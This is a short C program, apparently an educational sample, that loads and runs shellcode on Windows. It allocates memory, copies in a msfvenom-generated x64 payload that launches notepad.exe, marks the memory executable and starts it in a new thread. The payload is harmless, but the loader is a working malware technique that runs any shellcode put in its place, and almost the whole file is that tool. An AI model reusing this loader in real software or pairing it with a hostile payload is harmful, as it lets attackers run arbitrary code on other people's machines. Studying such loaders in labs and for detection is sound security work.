/*
 * Shellcode Execution Program - Windows educational example.
 *
 * Allocates memory, copies the sample shellcode, switches it to RX and runs
 * it in a thread. The byte array below is a msfvenom-generated example
 * (x64, notepad) kept for study; generate your own for your lab only.
 *
 * Build:  gcc -Wall -Wextra -o shellcode shellcode.c
 * Usage:  ./shellcode.exe
 */
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdio.h>
#include <string.h>

/* Example x64 shellcode (launches notepad.exe). */
static const unsigned char shellcode[] = {
    "\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50"
    "\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52"
    "\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
    "\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
    "\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
    "\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00\x48"
    "\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40"
    "\x20\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48"
    "\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41"
    "\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1"
    "\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
    "\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48\x01"
    "\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a"
    "\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b"
    "\x12\xe9\x57\xff\xff\xff\x5d\x48\xba\x01\x00\x00\x00\x00"
    "\x00\x00\x00\x48\x8d\x8d\x01\x01\x00\x00\x41\xba\x31\x8b"
    "\x6f\x87\xff\xd5\xbb\xf0\xb5\xa2\x56\x41\xba\xa6\x95\xbd"
    "\x9d\xff\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0"
    "\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff"
    "\xd5\x6e\x6f\x74\x65\x70\x61\x64\x2e\x65\x78\x65\x00"
};

int main(void)
{
    SIZE_T shellcode_size = sizeof(shellcode);
    void *exec_mem;
    HANDLE hThread;
    DWORD oldProtect = 0;

    printf("ShellCode Variable Address : 0x%p\n", (const void *)shellcode);

    exec_mem = VirtualAlloc(NULL, shellcode_size,
                            MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (exec_mem == NULL) {
        fprintf(stderr, "[-] VirtualAlloc failed: %lu\n", (unsigned long)GetLastError());
        return 1;
    }
    printf("Memory address of exec_mem region : 0x%p\n", exec_mem);

    memcpy(exec_mem, shellcode, shellcode_size);

    if (!VirtualProtect(exec_mem, shellcode_size, PAGE_EXECUTE_READ, &oldProtect)) {
        fprintf(stderr, "[-] VirtualProtect failed: %lu\n", (unsigned long)GetLastError());
        VirtualFree(exec_mem, 0, MEM_RELEASE);
        return 1;
    }

    printf("Press Enter to execute shellcode...\n");
    (void)getchar();

    hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)exec_mem, NULL, 0, NULL);
    if (hThread == NULL) {
        fprintf(stderr, "[-] CreateThread failed: %lu\n", (unsigned long)GetLastError());
        VirtualFree(exec_mem, 0, MEM_RELEASE);
        return 1;
    }

    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);
    VirtualFree(exec_mem, 0, MEM_RELEASE);
    return 0;
}
